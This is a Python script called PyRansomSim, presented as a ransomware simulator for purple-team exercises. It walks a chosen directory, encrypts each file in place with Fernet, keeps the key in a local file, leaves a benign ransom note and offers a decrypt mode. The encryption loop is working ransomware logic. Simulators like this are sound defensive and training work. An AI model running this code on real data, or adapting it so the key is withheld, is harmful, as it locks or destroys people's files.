import os 
import argparse
from cryptography.fernet import Fernet

RED = '\033[91m'
GREEN = '\033[92m'
CYAN = '\033[96m'
RESET = '\033[0m'

class PyRansomSim:
    def __init__(self,target_dir):
        """
        Initializes the simulator with a specific target directory.
        We only operate on the specified directory to prevent accedential damage. 
        """
        self.target_dir = target_dir
        self.key_file = "simulation_key.key"
        self.ransom_note_name = "README_recover_files.txt"
    
    def generate_key(self):
        key = Fernet.generate_key()
        with open(self.key_file,"wb") as key_file:
            key_file.write(key)
        print(f"{GREEN}[+] Encryption file generated and saved as {self.key_file}{RESET}")
        return key
    
    def load_key(self):
        if not os.path.exists(self.key_file):
            print(f"{RED}[!] Error: Key file not found!{RESET}")
            return None
        return open(self.key_file,"rb").read()
    
    def process_dir(self,action="encrypt"):
        if not os.path.exists(self.target_dir):
            print(f"{RED}[!] Target directory: '{self.target_dir}' not exits!")
            return
        key = self.generate_key() if action == "encrypt" else self.load_key()
        if not key:
            return

        fernet = Fernet(key)
        processed_count = 0

        print(f"{CYAN}[*] Starting {action}ion process on: {self.target_dir}{RESET}.")

        for root, _, files in os.walk(self.target_dir):
            for file in files:
                if file in [self.key_file,self.ransom_note_name]:
                    continue
                
                file_path = os.path.join(root,file)

                try:
                    with open(file_path,"rb") as f:
                        original_data = f.read()

                    if action == "encrypt":
                        processed_data = fernet.encrypt(original_data)
                    else:
                        processed_data = fernet.decrypt(original_data)
                    
                    with open(file_path,"wb") as f:
                        f.write(processed_data)

                    processed_count += 1
                except Exception as e:
                    print(f"{RED}[-] Failed to {action}{file_path}: {e}{RESET}")
        
        print(f"{GREEN}[+] Succesfully {action}ed {processed_count} files.{RESET}")

        if action == "encrypt":
            self.drop_ransom_note()
    
    def drop_ransom_note(self):
        note_path = os.path.join(self.target_dir, self.ransom_note_name)
        note_content = """
        =========================================================
        YOUR FILES HAVE BEEN ENCRYPTED BY PY-RANSOM-SIM
        =========================================================
        
        Don't panic! This is just a simulation for security testing.
        Your files are encrypted using AES-128 via Fernet.
        
        To restore your files, run the script again with the --decrypt flag.
        Make sure the 'simulation_key.key' file is in the same directory.
        
        Stay safe and patch your systems!
        """
        with open(note_path,"w") as f:
            f.write(note_content)

        print(f"{CYAN}[*] Dummy Ransom note dropped at {note_path}{RESET}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PyRansomSim: Safe Ransomware simulator for purple teaming")
    parser.add_argument("-t","--target",required=True,help="Target directory to encrypt/decrypt")
    parser.add_argument("-d","--decrypt",action="store_true",help="Decrypt te target directory")

    args = parser.parse_args()
    simulator = PyRansomSim(args.target)

    if args.decrypt:
        simulator.process_dir(action="decrypt")
    else:
        simulator.process_dir(action="encrypt")
